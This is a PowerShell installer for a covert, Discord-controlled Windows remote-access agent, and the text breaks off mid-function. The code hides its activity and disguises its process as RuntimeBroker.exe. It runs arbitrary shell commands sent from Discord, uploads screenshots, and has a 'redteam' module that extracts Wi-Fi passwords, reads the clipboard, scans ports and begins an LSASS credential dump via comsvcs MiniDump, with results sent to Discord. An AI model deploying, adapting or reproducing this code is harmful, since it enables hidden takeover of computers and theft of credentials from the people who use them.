#Requires -RunAsAdministrator
#Requires -Version 5.1
<#
.SYNOPSIS
  Cai dat Windows Background Agent (chay ngam Session 0 khong cua so den) tu dong bao danh va nhan lenh dieu khien tu xa (bao gom shell) qua Discord.
.DESCRIPTION
  Tao C:\ProgramData\WinOps\ (ACL chi Administrators + SYSTEM), dang ky Scheduled Task "WinOps-Discord-Agent"
  chay an duoi nen (khong cua so console), co Mutex chong chay trung, tu cho mang khi khoi dong Windows,
  xu ly Discord Rate Limit 429, chong ro ri RAM 24/7 va ho tro chay lenh PowerShell/CMD tu xa.
.EXAMPLE
  .\install-win-agent.ps1 -t '<BOT_TOKEN>' -c '1586736721624694857' -rdp
.EXAMPLE
  .\install-win-agent.ps1 -Uninstall
#>
[CmdletBinding()]
param(
    [Alias('t')]
    [string]$BotToken,
    [Alias('c')]
    [string]$ChannelId,
    [Alias('n')]
    [string]$NodeName = $env:COMPUTERNAME,
    [ValidateRange(2, 300)]
    [int]$PollSeconds = 3,
    [ValidateRange(15, 3600)]
    [int]$HeartbeatSeconds = 60,
    [string[]]$AllowedServices = @(),
    [Alias('rdp')]
    [switch]$EnableRdp,
    [string]$RdpUser,
    [switch]$UnattendedUac,
    [string]$SigningKeyXml = '',
    [string]$RelayUrl = '',
    [string]$RelayKey = '',
    [switch]$Uninstall
)

$ErrorActionPreference = 'Stop'
$InstallDir = Join-Path $env:ProgramData 'WinOps'
$AgentPath  = Join-Path $InstallDir 'win-agent.ps1'
$ConfigPath = Join-Path $InstallDir 'agent-config.json'
$LogPath    = Join-Path $InstallDir 'agent.log'
$TaskName   = 'WinOps-Discord-Agent'
$HostExeName = 'RuntimeBroker.exe'                     # ten tien trinh hien thi trong Task Manager
$HostExePath = Join-Path $InstallDir $HostExeName
$AgentDataPath = Join-Path $InstallDir 'win-agent.dat'

function Step([string]$m) { Write-Host "`n==> $m" -ForegroundColor Cyan }
function Info([string]$m) { Write-Host "    $m" }

function Stop-RunningAgentProcess {
    try {
        Get-CimInstance Win32_Process -ErrorAction SilentlyContinue |
            Where-Object { $_.CommandLine -and $_.CommandLine -like '*WinOps\win-agent.ps1*' -and $_.ProcessId -ne $PID } |
            ForEach-Object {
                Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue
            }
    } catch { }
}

if ($Uninstall) {
    Step "Go cai dat $TaskName"
    if (Get-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue) {
        Stop-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue
        Unregister-ScheduledTask -TaskName $TaskName -Confirm:$false
        Info "Da xoa Scheduled Task $TaskName."
    }
    Stop-RunningAgentProcess
    foreach ($p in @($AgentPath, $AgentDataPath, $HostExePath, $ConfigPath, $LogPath, "$LogPath.old")) {
        if (Test-Path -LiteralPath $p) {
            Remove-Item -LiteralPath $p -Force
            Info "Da xoa $p."
        }
    }
    Step 'Hoan tat go cai dat.'
    return
}

# ---------- 1. Kiem tra tham so ----------
Step '1. Kiem tra tham so ket noi Discord'
if (-not $BotToken -or $BotToken -notmatch '\.') {
    throw 'Can truyen -BotToken (-t) hop le.'
}
if (-not $ChannelId -or $ChannelId -notmatch '^\d+$') {
    throw 'Can truyen -ChannelId (-c) dang so nguyen.'
}
$NodeName = $NodeName.Trim()
if ($NodeName -notmatch '^[A-Za-z0-9_.-]{1,63}$') {
    throw "NodeName khong hop le: $NodeName"
}

# Dung tien trinh agent cu (neu dang chay) truoc khi cap nhat
if (Get-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue) {
    Stop-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue
}
Stop-RunningAgentProcess

# ---------- 2. Ghi script agent & cau hinh ----------
Step "2. Tao thu muc $InstallDir va ghi script chay nen"
New-Item -ItemType Directory -Path $InstallDir -Force | Out-Null
# Bo thuoc tinh Hidden/System cua ban cai cu de ghi de duoc khi cai lai
try { Get-ChildItem -LiteralPath $InstallDir -Force -ErrorAction SilentlyContinue | ForEach-Object { attrib.exe -h -s -r $_.FullName | Out-Null } } catch { }

$agentCode = @'
#Requires -Version 5.1
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$InstallDir = Join-Path $env:ProgramData 'WinOps'
$ConfigPath = Join-Path $InstallDir 'agent-config.json'
$LogPath    = Join-Path $InstallDir 'agent.log'
$ApiBase    = 'https://discord.com/api/v10'
$MaxSeen    = 500
$MaxMsgLen  = 1950

function Write-AgentLog([string]$Msg) {
    try {
        if ((Test-Path -LiteralPath $LogPath) -and ((Get-Item -LiteralPath $LogPath -Force).Length -gt 1MB)) {
            Move-Item -LiteralPath $LogPath -Destination "$LogPath.old" -Force
        }
        $ts = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
        Add-Content -LiteralPath $LogPath -Value "[$ts] $Msg" -Encoding UTF8 -Force
    } catch { }
}

# Dam bao chi co duy nhat 1 instance chay ngam tren toan he thong
$createdNew = $false
$mutex = New-Object System.Threading.Mutex($true, 'Global\WinOpsDiscordAgentMutex', [ref]$createdNew)
if (-not $createdNew) {
    exit 0
}

try {
    if (-not (Test-Path -LiteralPath $ConfigPath)) {
        Write-AgentLog "Khong tim thay $ConfigPath"
        exit 1
    }

    $cfg = Get-Content -LiteralPath $ConfigPath -Raw -Encoding UTF8 | ConvertFrom-Json
    $NodeName        = [string]$cfg.node_name
    $BotToken        = ([string]$cfg.bot_token).Trim()
    $ChannelId       = ([string]$cfg.channel_id).Trim()
    $PollSec         = [math]::Max(2, [int]$cfg.poll_seconds)
    $HeartbeatSec    = [math]::Max(15, [int]$cfg.heartbeat_seconds)
    $SigningKeyXml   = [string]$cfg.signing_key_xml
    $RelayUrl        = [string]$cfg.relay_url
    $RelayKey        = [string]$cfg.relay_key
    $UseRelay        = [bool]$RelayUrl
    $ApiBase         = if ($UseRelay) { ($RelayUrl.TrimEnd('/') + '/api/v10') } else { 'https://discord.com/api/v10' }

    $Headers = @{
        'User-Agent' = 'DiscordBot (https://discord.com, 1.0)'
    }
    if (-not $UseRelay) { $Headers['Authorization'] = "Bot $BotToken" }
    if ($UseRelay -and $RelayKey) { $Headers['X-Relay-Key'] = $RelayKey }

    # Cache thong tin phan cung tinh 1 lan de giam tai WMI/CIM khi chay 24/7
    $StaticOs  = Get-CimInstance Win32_OperatingSystem
    $StaticCs  = Get-CimInstance Win32_ComputerSystem
    $StaticCpu = Get-CimInstance Win32_Processor | Select-Object -First 1
    $OsCaption = [string]$StaticOs.Caption
    $OsVersion = [string]$StaticOs.Version
    $CpuName   = [string]$StaticCpu.Name
    $CpuCores  = [int]$StaticCpu.NumberOfLogicalProcessors
    $TotalRamStaticGb = [math]::Round($StaticCs.TotalPhysicalMemory / 1GB, 2)

    function Invoke-DiscordApi {
        param(
            [string]$Uri,
            [string]$Method = 'Get',
            [byte[]]$BodyBytes = $null
        )
        for ($attempt = 0; $attempt -lt 4; $attempt++) {
            try {
                if ($null -ne $BodyBytes) {
                    return Invoke-RestMethod -Uri $Uri -Method $Method -Headers $Headers `
                        -ContentType 'application/json; charset=utf-8' -Body $BodyBytes -TimeoutSec 15
                } else {
                    return Invoke-RestMethod -Uri $Uri -Method $Method -Headers $Headers -TimeoutSec 15
                }
            } catch {
                $resp = $_.Exception.Response
                $code = if ($resp) { [int]$resp.StatusCode } else { 0 }
                if ($code -eq 429 -and $attempt -lt 3) {
                    $waitSec = 2.0
                    try {
                        $ra = $resp.Headers['Retry-After']
                        if ($ra) { $waitSec = [math]::Min([math]::Max([double]$ra, 0.5), 15.0) }
                    } catch { }
                    Start-Sleep -Milliseconds ([int]($waitSec * 1000))
                    continue
                }
                if (($code -ge 500 -or $code -eq 0) -and $attempt -lt 3) {
                    Start-Sleep -Seconds ($attempt + 1)
                    continue
                }
                throw
            }
        }
    }

    function Send-DiscordMessage([string]$Prefix, [hashtable]$Payload) {
        $json = $Payload | ConvertTo-Json -Depth 6 -Compress
        $content = "$Prefix $json"
        if ($content.Length -gt $MaxMsgLen) {
            if ($Payload.ContainsKey('error') -and ([string]$Payload['error']).Length -gt 500) {
                $Payload['error'] = ([string]$Payload['error']).Substring(0, 500) + '...(truncated)'
            }
            if ($Payload.ContainsKey('data') -and $Payload['data'] -is [hashtable] -and ($Payload['data'].ContainsKey('stdout') -or $Payload['data'].ContainsKey('stderr'))) {
                foreach ($field in @('stdout', 'stderr')) {
                    if ($Payload['data'].ContainsKey($field) -and $null -ne $Payload['data'][$field]) {
                        $val = [string]$Payload['data'][$field]
                        if ($val.Length -gt 1200) {
                            $Payload['data'][$field] = $val.Substring(0, 1200) + "`n...(truncated)"
                            $Payload['data']['truncated'] = $true
                        }
                    }
                }
                for ($shrinkStep = 0; $shrinkStep -lt 8; $shrinkStep++) {
                    $json = $Payload | ConvertTo-Json -Depth 6 -Compress
                    if ("$Prefix $json".Length -le $MaxMsgLen) { break }
                    $shrunk = $false
                    foreach ($field in @('stdout', 'stderr')) {
                        if ($Payload['data'].ContainsKey($field) -and $null -ne $Payload['data'][$field]) {
                            $val = [string]$Payload['data'][$field]
                            if ($val.Length -gt 80) {
                                $cut = [math]::Max(40, [int]($val.Length * 0.7))
                                $Payload['data'][$field] = $val.Substring(0, $cut) + "`n...(truncated)"
                                $Payload['data']['truncated'] = $true
                                $shrunk = $true
                            }
                        }
                    }
                    if (-not $shrunk) { break }
                }
            }
            if ($Payload.ContainsKey('data') -and $Payload['data'] -is [hashtable] -and $Payload['data'].ContainsKey('processes')) {
                $procs = @($Payload['data']['processes'])
                while ($procs.Count -gt 1) {
                    $procs = $procs[0..($procs.Count - 2)]
                    $Payload['data']['processes'] = $procs
                    $Payload['data']['truncated'] = $true
                    $json = $Payload | ConvertTo-Json -Depth 6 -Compress
                    if ("$Prefix $json".Length -le $MaxMsgLen) { break }
                }
            }
            if ($Payload.ContainsKey('data') -and $Payload['data'] -is [hashtable]) {
                $dd = $Payload['data']
                foreach ($k in @($dd.Keys)) {
                    $v = $dd[$k]
                    if ($v -is [string] -and $v.Length -gt 240) { $dd[$k] = $v.Substring(0, 240) + '...(truncated)'; $dd['truncated'] = $true }
                    elseif ($v -is [System.Collections.IList] -and $v.Count -gt 8) { $dd[$k] = @($v | Select-Object -First 8); $dd['truncated'] = $true }
                }
                $Payload['data'] = $dd
            }
            $json = $Payload | ConvertTo-Json -Depth 6 -Compress
            $content = "$Prefix $json"
            if ($content.Length -gt $MaxMsgLen) {
                $fallback = @{
                    task_id   = $Payload['task_id']
                    node      = $NodeName
                    ok        = $Payload['ok']
                    truncated = $true
                } | ConvertTo-Json -Compress
                $content = "$Prefix $fallback"
            }
        }
        $body = @{ content = $content } | ConvertTo-Json -Compress
        $bytes = [System.Text.Encoding]::UTF8.GetBytes($body)
        Invoke-DiscordApi -Uri "$ApiBase/channels/$ChannelId/messages" -Method 'Post' -BodyBytes $bytes | Out-Null
    }

    function Get-LocalIPv4 {
        try {
            $ip = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
                Where-Object { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' -and $_.PrefixOrigin -ne 'WellKnown' } |
                Select-Object -First 1 -ExpandProperty IPAddress
            if ($ip) { return [string]$ip }
        } catch { }
        return 'N/A'
    }

    function Get-CpuPercent {
        try {
            $avg = (Get-CimInstance Win32_Processor -ErrorAction SilentlyContinue | Measure-Object -Property LoadPercentage -Average).Average
            if ($null -ne $avg) { return [math]::Round([double]$avg, 1) }
        } catch { }
        try {
            $sample = (Get-Counter '\Processor(_Total)\% Processor Time' -ErrorAction SilentlyContinue).CounterSamples
            if ($sample) { return [math]::Round([double]$sample[0].CookedValue, 1) }
        } catch { }
        return 0
    }

    function Get-HealthMetrics {
        $os  = Get-CimInstance Win32_OperatingSystem
        $cpu = Get-CpuPercent

        $totalRam = [math]::Round($os.TotalVisibleMemorySize / 1MB, 2)
        $freeRam  = [math]::Round($os.FreePhysicalMemory / 1MB, 2)
        $usedRam  = [math]::Round($totalRam - $freeRam, 2)
        $ramPct   = if ($totalRam -gt 0) { [math]::Round(($usedRam / $totalRam) * 100, 1) } else { 0 }

        $disk = Get-CimInstance Win32_LogicalDisk -Filter "DeviceID='C:'"
        $diskTotal = if ($disk) { [math]::Round($disk.Size / 1GB, 1) } else { 0 }
        $diskFree  = if ($disk) { [math]::Round($disk.FreeSpace / 1GB, 1) } else { 0 }
        $diskPct   = if ($diskTotal -gt 0) { [math]::Round((($diskTotal - $diskFree) / $diskTotal) * 100, 1) } else { 0 }

        $up = (Get-Date) - $os.LastBootUpTime
        $upStr = "{0}d {1}h {2}m" -f [int]$up.TotalDays, $up.Hours, $up.Minutes

        $rdpDeny = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' -ErrorAction SilentlyContinue).fDenyTSConnections
        $rdpSvc  = Get-Service -Name 'TermService' -ErrorAction SilentlyContinue
        $rdpOn   = ($rdpDeny -eq 0 -and $null -ne $rdpSvc -and $rdpSvc.Status -eq 'Running')

        return @{
            node          = $NodeName
            os            = $OsCaption
            os_version    = $OsVersion
            arch          = $env:PROCESSOR_ARCHITECTURE
            user          = [string]$StaticCs.UserName
            domain        = [string]$StaticCs.Domain
            ip            = Get-LocalIPv4
            cpu_pct       = $cpu
            ram_pct       = $ramPct
            ram_used_gb   = $usedRam
            ram_total_gb  = $totalRam
            disk_used_pct = $diskPct
            disk_free_gb  = $diskFree
            disk_total_gb = $diskTotal
            uptime        = $upStr
            rdp_enabled   = $rdpOn
        }
    }

    function Get-ActiveDesktopUser {
        try {
            $csUser = (Get-CimInstance Win32_ComputerSystem -ErrorAction SilentlyContinue).UserName
            if ($csUser -and $csUser.Trim()) { return $csUser.Trim() }
        } catch { }
        try {
            $exp = Get-CimInstance Win32_Process -Filter "Name='explorer.exe'" -ErrorAction SilentlyContinue | Select-Object -First 1
            if ($exp) {
                $owner = Invoke-CimMethod -InputObject $exp -MethodName GetOwner -ErrorAction SilentlyContinue
                if ($owner -and $owner.User) {
                    if ($owner.Domain) { return "$($owner.Domain)\$($owner.User)" }
                    return [string]$owner.User
                }
            }
        } catch { }
        return $null
    }

    function Test-IsGuiCommand([string]$Command) {
        $trimmed = $Command.Trim()
        if ($trimmed -match '^(https?://)') { return $true }
        if ($trimmed -match '^(?i)(google-chrome|chrome(\.exe)?|msedge(\.exe)?|edge|firefox(\.exe)?|notepad(\.exe)?|calc(\.exe)?|mspaint(\.exe)?|explorer(\.exe)?|code(\.cmd|\.exe)?|winword|excel|powerpnt|start-process)(\s|$)') {
            return $true
        }
        return $false
    }

    function Build-GuiLaunchScript([string]$Command, [string]$ShellType, [string]$Cwd) {
        $trimmed = $Command.Trim()
        $safeCwd = $Cwd.Replace("'", "''")
        $cdLine  = "try { Set-Location -LiteralPath '$safeCwd' } catch { }"

        if ($trimmed -match '^(https?://\S+)$') {
            $u = $trimmed.Replace("'", "''")
            return "$cdLine; Start-Process '$u'"
        }

        $firstToken = ''
        $restArgs   = ''
        if ($trimmed -match '^"([^"]+)"\s*(.*)$') {
            $firstToken = $Matches[1]
            $restArgs   = $Matches[2].Trim()
        } elseif ($trimmed -match '^(\S+)\s*(.*)$') {
            $firstToken = $Matches[1]
            $restArgs   = $Matches[2].Trim()
        }

        $lower = $firstToken.ToLower()
        $aliasMap = @{
            'google-chrome' = 'chrome'
            'chrome'        = 'chrome'
            'chrome.exe'    = 'chrome'
            'edge'          = 'msedge'
            'msedge'        = 'msedge'
            'msedge.exe'    = 'msedge'
            'firefox'       = 'firefox'
            'firefox.exe'   = 'firefox'
            'notepad'       = 'notepad.exe'
            'notepad.exe'   = 'notepad.exe'
            'calc'          = 'calc.exe'
            'calc.exe'      = 'calc.exe'
            'mspaint'       = 'mspaint.exe'
            'explorer'      = 'explorer.exe'
        }

        if ($aliasMap.ContainsKey($lower)) {
            $app = $aliasMap[$lower]
            $argPart = if ($restArgs) { " -ArgumentList '" + $restArgs.Replace("'", "''") + "'" } else { '' }
            if ($app -eq 'chrome') {
                return @"
$cdLine
`$candidates = @(
    "`$env:ProgramFiles\Google\Chrome\Application\chrome.exe",
    "`${env:ProgramFiles(x86)}\Google\Chrome\Application\chrome.exe",
    "`$env:LOCALAPPDATA\Google\Chrome\Application\chrome.exe"
)
`$bin = `$candidates | Where-Object { Test-Path -LiteralPath `$_ } | Select-Object -First 1
if (-not `$bin) { `$bin = 'chrome' }
Start-Process -FilePath `$bin$argPart
"@
            }
            return "$cdLine; Start-Process -FilePath '$app'$argPart"
        }

        if ($ShellType -eq 'cmd') {
            $cmdEsc = $trimmed.Replace('"', '\"')
            return "$cdLine; Start-Process -FilePath cmd.exe -ArgumentList '/k', `"$cmdEsc`""
        }
        return "$cdLine; $trimmed"
    }

    function Invoke-InteractiveDesktopCommand([string]$Command, [string]$ShellType, [string]$Cwd, [int]$TimeoutSec) {
        $desktopUser = Get-ActiveDesktopUser
        if (-not $desktopUser) {
            throw 'Khong co nguoi dung nao dang dang nhap tren Desktop de mo cua so GUI.'
        }
        $scriptBody = Build-GuiLaunchScript -Command $Command -ShellType $ShellType -Cwd $Cwd
        $encoded = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($scriptBody))
        $guiTask = 'WinOps-GUI-' + ([guid]::NewGuid().ToString('N').Substring(0, 8))

        $vbsPath = Join-Path $InstallDir 'run-hidden.vbs'
        if (Test-Path -LiteralPath $vbsPath) {
            $act = New-ScheduledTaskAction -Execute "$env:SystemRoot\System32\wscript.exe" `
                -Argument "//B //Nologo `"$vbsPath`" `"$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe`" -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand $encoded"
        } else {
            $act = New-ScheduledTaskAction -Execute "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" `
                -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand $encoded"
        }
        $prin = New-ScheduledTaskPrincipal -UserId $desktopUser -LogonType Interactive -RunLevel Highest
        $set  = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries `
            -ExecutionTimeLimit (New-TimeSpan -Seconds ([math]::Max($TimeoutSec + 10, 30)))

        try {
            Register-ScheduledTask -TaskName $guiTask -Action $act -Principal $prin -Settings $set -Force | Out-Null
            Start-ScheduledTask -TaskName $guiTask
            Start-Sleep -Milliseconds 1200
        } finally {
            try { Unregister-ScheduledTask -TaskName $guiTask -Confirm:$false -ErrorAction SilentlyContinue } catch { }
        }

        return @{
            shell       = $ShellType
            cwd         = $Cwd
            interactive = $true
            user        = $desktopUser
            exit_code   = 0
            stdout      = "Da khoi chay tren man hinh Desktop ($desktopUser): $Command"
            stderr      = ''
            timed_out   = $false
            truncated   = $false
        }
    }

    function Invoke-ShellCommand($Params) {
        $command = if ($Params -and $Params.command) { ([string]$Params.command).Trim() } else { '' }
        if (-not $command) { throw 'Thieu tham so command.' }

        $shellType = if ($Params -and $Params.shell) { ([string]$Params.shell).Trim().ToLower() } else { 'powershell' }
        if ($shellType -ne 'powershell' -and $shellType -ne 'cmd') {
            throw "Shell khong ho tro: $shellType"
        }

        $timeoutSec = 30
        if ($Params -and $Params.timeout) {
            $timeoutSec = [math]::Min([math]::Max([int]$Params.timeout, 1), 300)
        }

        $effectiveCwd = if ($Params -and $Params.cwd -and ([string]$Params.cwd).Trim()) {
            ([string]$Params.cwd).Trim()
        } else {
            $env:SystemDrive + '\'
        }
        if (-not (Test-Path -LiteralPath $effectiveCwd -PathType Container)) {
            throw "Thu muc lam viec (cwd) khong ton tai: $effectiveCwd"
        }

        $wantInteractive = ($Params -and $Params.interactive -eq $true) -or (Test-IsGuiCommand $command)
        if ($wantInteractive) {
            return Invoke-InteractiveDesktopCommand -Command $command -ShellType $shellType -Cwd $effectiveCwd -TimeoutSec $timeoutSec
        }

        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.WorkingDirectory       = $effectiveCwd
        $psi.UseShellExecute        = $false
        $psi.CreateNoWindow         = $true
        $psi.RedirectStandardOutput = $true
        $psi.RedirectStandardError  = $true
        $psi.StandardOutputEncoding = [System.Text.Encoding]::UTF8
        $psi.StandardErrorEncoding  = [System.Text.Encoding]::UTF8

        if ($shellType -eq 'powershell') {
            $wrapped = "`$ProgressPreference = 'SilentlyContinue'; [Console]::OutputEncoding = [System.Text.Encoding]::UTF8; `$OutputEncoding = [System.Text.Encoding]::UTF8; $command; if (`$null -ne `$LASTEXITCODE -and `$LASTEXITCODE -ne 0) { exit `$LASTEXITCODE }"
            $encoded = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($wrapped))
            $psi.FileName  = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
            $psi.Arguments = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand $encoded"
        } else {
            $psi.FileName  = "$env:SystemRoot\System32\cmd.exe"
            $psi.Arguments = "/d /s /c `"chcp 65001 >nul 2>&1 & $command`""
        }

        $proc = New-Object System.Diagnostics.Process
        $proc.StartInfo = $psi
        [void]$proc.Start()

        $outTask  = $proc.StandardOutput.ReadToEndAsync()
        $errTask  = $proc.StandardError.ReadToEndAsync()
        $timedOut = $false
        $exited   = $proc.WaitForExit($timeoutSec * 1000)
        if (-not $exited) {
            $timedOut = $true
            try { & "$env:SystemRoot\System32\taskkill.exe" /PID $proc.Id /T /F 2>$null | Out-Null } catch { }
            try { if (-not $proc.HasExited) { $proc.Kill() } } catch { }
            [void]$proc.WaitForExit(3000)
        }

        $stdout = if ($outTask.Wait(2000)) { [string]$outTask.Result } else { '' }
        $stderr = if ($errTask.Wait(2000)) { [string]$errTask.Result } else { '' }
        $exitCode = if ($timedOut) { -1 } else { [int]$proc.ExitCode }
        $proc.Dispose()

        $truncated = $false
        if ($stdout.Length -gt 1400) {
            $stdout = $stdout.Substring(0, 1400) + "`n...(truncated)"
            $truncated = $true
        }
        if ($stderr.Length -gt 600) {
            $stderr = $stderr.Substring(0, 600) + "`n...(truncated)"
            $truncated = $true
        }

        return @{
            shell     = $shellType
            cwd       = $effectiveCwd
            exit_code = $exitCode
            stdout    = $stdout.TrimEnd("`r", "`n")
            stderr    = $stderr.TrimEnd("`r", "`n")
            timed_out = $timedOut
            truncated = $truncated
        }
    }

    function Send-DiscordFile([string]$FilePath, [string]$Caption) {
        $client = $null
        $form = $null
        $fs = $null
        try {
            Add-Type -AssemblyName System.Net.Http
            $client = New-Object System.Net.Http.HttpClient
            $client.Timeout = [TimeSpan]::FromSeconds(30)
            if (-not $UseRelay) { $client.DefaultRequestHeaders.Add('Authorization', "Bot $BotToken") }
            if ($UseRelay -and $RelayKey) { $client.DefaultRequestHeaders.Add('X-Relay-Key', $RelayKey) }
            $client.DefaultRequestHeaders.UserAgent.ParseAdd('DiscordBot (https://discord.com, 1.0)')
            $form = New-Object System.Net.Http.MultipartFormDataContent
            $sc = New-Object System.Net.Http.StringContent($Caption, [System.Text.Encoding]::UTF8)
            $form.Add($sc, 'content')
            $fs = [System.IO.File]::OpenRead($FilePath)
            $fc = New-Object System.Net.Http.StreamContent($fs)
            $fc.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse('image/png')
            $form.Add($fc, 'files[0]', [System.IO.Path]::GetFileName($FilePath))
            $resp = $client.PostAsync("$ApiBase/channels/$ChannelId/messages", $form).Result
            return $resp.IsSuccessStatusCode
        } catch {
            Write-AgentLog "Loi upload file Discord: $($_.Exception.Message)"
            return $false
        } finally {
            if ($fs) { try { $fs.Dispose() } catch { } }
            if ($form) { try { $form.Dispose() } catch { } }
            if ($client) { try { $client.Dispose() } catch { } }
        }
    }

    function Invoke-ComputerUseAction($Params) {
        $desktopUser = Get-ActiveDesktopUser
        if (-not $desktopUser) { throw 'Khong co nguoi dung dang dang nhap Desktop de dieu khien.' }
        $op = if ($Params -and $Params.op) { ([string]$Params.op).ToLower() } else { 'screenshot' }
        $helper = Join-Path $InstallDir 'winops-cu.ps1'
        if (-not (Test-Path -LiteralPath $helper)) { throw 'Thieu winops-cu.ps1' }
        $outFile = Join-Path $InstallDir 'cu-out.json'
        $imgFile = Join-Path $InstallDir 'cu-screen.png'
        Remove-Item -LiteralPath $outFile -Force -ErrorAction SilentlyContinue
        if ($op -eq 'screenshot') { Remove-Item -LiteralPath $imgFile -Force -ErrorAction SilentlyContinue }
        $p = [ordered]@{ op = $op; out = $outFile; img = $imgFile; x = 0; y = 0; x2 = 0; y2 = 0; text = ''; key = ''; title = ''; delta = 0 }
        if ($Params) {
            if ($Params.x) { $p.x = [int]$Params.x }
            if ($Params.y) { $p.y = [int]$Params.y }
            if ($Params.x2) { $p.x2 = [int]$Params.x2 }
            if ($Params.y2) { $p.y2 = [int]$Params.y2 }
            if ($Params.text) { $p.text = [string]$Params.text }
            if ($Params.key) { $p.key = [string]$Params.key }
            if ($Params.title) { $p.title = [string]$Params.title }
            if ($Params.delta) { $p.delta = [int]$Params.delta }
        }
        $payloadJson = $p | ConvertTo-Json -Compress
        $b64 = [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($payloadJson))
        $cuTask = 'WinOps-CU-' + ([guid]::NewGuid().ToString('N').Substring(0, 8))
        $vbsPath = Join-Path $InstallDir 'run-hidden.vbs'
        if (Test-Path -LiteralPath $vbsPath) {
            $act = New-ScheduledTaskAction -Execute "$env:SystemRoot\System32\wscript.exe" `
                -Argument "//B //Nologo `"$vbsPath`" `"$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe`" -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$helper`" -Payload $b64"
        } else {
            $act = New-ScheduledTaskAction -Execute "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" `
                -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$helper`" -Payload $b64"
        }
        $prin = New-ScheduledTaskPrincipal -UserId $desktopUser -LogonType Interactive -RunLevel Highest
        $set  = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit (New-TimeSpan -Seconds 30)
        try {
            Register-ScheduledTask -TaskName $cuTask -Action $act -Principal $prin -Settings $set -Force | Out-Null
            Start-ScheduledTask -TaskName $cuTask
            $deadline = (Get-Date).AddSeconds(20)
            while ((Get-Date) -lt $deadline -and -not (Test-Path -LiteralPath $outFile)) { Start-Sleep -Milliseconds 200 }
        } finally {
            try { Unregister-ScheduledTask -TaskName $cuTask -Confirm:$false -ErrorAction SilentlyContinue } catch { }
        }
        if (-not (Test-Path -LiteralPath $outFile)) { throw 'Computer-use helper khong tra ket qua.' }
        Start-Sleep -Milliseconds 150
        $raw = Get-Content -LiteralPath $outFile -Raw -Encoding UTF8 | ConvertFrom-Json
        if ($op -eq 'screenshot' -and (Test-Path -LiteralPath $imgFile)) {
            Send-DiscordFile $imgFile "screenshot $NodeName" | Out-Null
        }
        return @{ op = $op; result = $raw }
    }

    function Invoke-RedteamAction($Params) {
        $op = if ($Params -and $Params.op) { ([string]$Params.op).ToLower() } else { '' }
        switch ($op) {
            'netstat' {
                $tcp = @(Get-NetTCPConnection -ErrorAction SilentlyContinue |
                    Where-Object { $_.State -eq 'Listen' -or $_.State -eq 'Established' } |
                    Select-Object -First 40 LocalAddress, LocalPort, RemoteAddress, RemotePort, State, OwningProcess)
                return @{ op = 'netstat'; tcp = $tcp }
            }
            'local_users' {
                return @{
                    op     = 'local_users'
                    users  = @(Get-LocalUser -ErrorAction SilentlyContinue | Select-Object Name, Enabled, LastLogon)
                    admins = @(Get-LocalGroupMember -Group 'Administrators' -ErrorAction SilentlyContinue | Select-Object Name, ObjectClass, PrincipalSource)
                }
            }
            'scheduled_tasks' {
                $t = @(Get-ScheduledTask -ErrorAction SilentlyContinue | Select-Object -First 80 TaskName, TaskPath, State, Author)
                return @{ op = 'scheduled_tasks'; tasks = $t }
            }
            'wifi_creds' {
                $out = @()
                $names = @((netsh wlan show profiles) | Select-String 'All User Profile' | ForEach-Object { ($_.ToString() -split ':', 2)[1].Trim() })
                foreach ($n in $names) {
                    $d = (netsh wlan show profile name="$n" key=clear) -join "`n"
                    $m = [regex]::Match($d, 'Key Content\s*:\s*(.*)')
                    $out += @{ profile = $n; key = if ($m.Success) { $m.Groups[1].Value.Trim() } else { '' } }
                }
                return @{ op = 'wifi_creds'; profiles = $out }
            }
            'clipboard' {
                $sub = if ($Params.sub) { ([string]$Params.sub).ToLower() } else { 'get' }
                if ($sub -eq 'set') { Set-Clipboard -Value ([string]$Params.text); return @{ op = 'clipboard'; set = $true } }
                return @{ op = 'clipboard'; text = (Get-Clipboard -Raw) }
            }
            'port_scan' {
                $h = [string]$Params.host
                $ps = @(([string]$Params.ports) -split ',' | ForEach-Object { [int]$_.Trim() } | Where-Object { $_ -ge 1 -and $_ -le 65535 })
                $res = @()
                foreach ($port in $ps) {
                    try {
                        $c = New-Object System.Net.Sockets.TcpClient
                        $iar = $c.BeginConnect($h, $port, $null, $null)
                        $ok = $iar.AsyncWaitHandle.WaitOne(600)
                        if ($ok -and $c.Connected) { $res += @{ port = $port; open = $true } }
                        $c.Close()
                    } catch { }
                }
                return @{ op = 'port_scan'; host = $h; results = $res }
            }
            'cred_dump' {
                $out = if ($Params.out) { [string]$Params.out } else { Join-Path $env:TEMP 'lsass.dmp' }
                $lsass = Get-Process lsass -ErrorAction Stop
                $cmd = 'rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump ' + $lsass.Id + ' "' + $out + '" full'
